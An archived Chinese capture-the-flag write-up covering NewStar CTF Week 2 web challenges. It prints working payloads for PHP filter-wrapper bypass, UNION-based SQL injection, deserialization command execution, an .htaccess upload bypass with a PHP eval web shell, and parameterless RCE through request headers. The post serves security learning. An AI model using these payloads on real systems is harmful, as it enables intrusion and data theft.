---
title: NewStar CTF WEEK 2
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/1837dhw7.html
published_at: '2023-10-13'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- WP
summary: 新手赛，感谢主办方
license: 版权归原作者所有
content_hash: sha256:4198f753c55d7d805f7b6ebbf76d93b064973d4f9c1a79ea763db63ad371705f
---

> **原文标题**：NewStar CTF WEEK 2
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/1837dhw7.html>
> **发布日期**：2023-10-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 游戏高手

简单的JS小游戏

**如果你像我一样无聊，你可以尝试将飞机拉至最下方，静等flag**

![image-20231013201850838](./images/01.webp)

找到了下面这段代码，大概就是玩够分数给你信息的意思

![image-20231013202021581](./images/02.webp)

这里执行在控制台进行变量定义，然后直接去送，得到flag

![image-20231013202154600](./images/03.webp)

## include 0。0

源代码如下

```php
<?php
highlight_file(__FILE__);
// FLAG in the flag.php
$file = $_GET['file'];
if(isset($file) && !preg_match('/base|rot/i',$file)){
    @include($file);
}else{
    die("nope");
}
?> nope
```

考伪协议，过滤了base和rot，这里用其他编码进行绕过

```awk
php://filter/convert.iconv.UCS-2LE.UCS-2BE/resource=flag.php
```

解密脚本

```php
<?php
$stringa = "获得的加密字符";
$stringb = mb_convert_encoding($stringa, 'UCS-2LE', 'UCS-2BE');

echo $stringb;
?>
```

## ez_sql

sql注入，大写绕过，列数5列，直接看出来的

爆库名

```apache
Union Select 1,2,3,4,dataabse() --+
```

爆表名

```pgsql
unioN Select 1,2,3,4,Group_Concat(Table_nAme) fRom infoRmAtion_schemA.tAbles whEre tAble_schemA='ctf' #
```

爆列名

```pgsql
Union Select 1,2,3,4,gRoup_coNcat(cOlumn_nAme) fRom infOrmAtion_schEma.cOlumns whEre tAble_Name='here_is_flag' --+
```

爆内容

```apache
Union sElect 1,2,4,3,gRoup_cOncat(flag) fRom here_is_flag --+
```

## Unserialize？

实例化类自动触发destruct类，利用echo触发tostring方法，进行命令执行

**payload：**

```php
<?php
class evil {
    private $cmd='nl /th1s_1s_fffflllll4444aaaggggg';
}
$a = new evil();
echo urlencode(serialize($a));
?>
```

## Upload again!

经过测试发现是对shell的内容进行了检查，感觉是检查了问号，文件后缀也做了过滤，php指定是传不上去了，这里使用.htaccess配置文件解析.jpg后缀进行绕过

.htaccess

```applescript
AddType application/x-httpd-php .jpg
```

chu0.jpg

```xml
GIF89a
<script language="php"> eval($_POST['chu0']); </script>
```

![image-20231013203719913](./images/04.webp)

## R!!C!!E!!

首先是一个.git信息泄露，用GitHack-master获取.git的内容

源码如下：bo0g1pop.php

```php
<?php
highlight_file(__FILE__);
if (';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['star'])) {
    if(!preg_match('/high|get_defined_vars|scandir|var_dump|read|file|php|curent|end/i',$_GET['star'])){
        eval($_GET['star']);
    }
}
```

经典的无参数rce，payload如下

```
eval(array_pop(getallheaders()));   //getall...获取请求头信息，pop出最后一个进行eval
```

请求头添加

```abnf
ZZZsd123=phpinfo();
//这里注意，请求头的首字母一定靠后，这样才能保证他是请求头的最后一个，才能被eval正确的执行
```
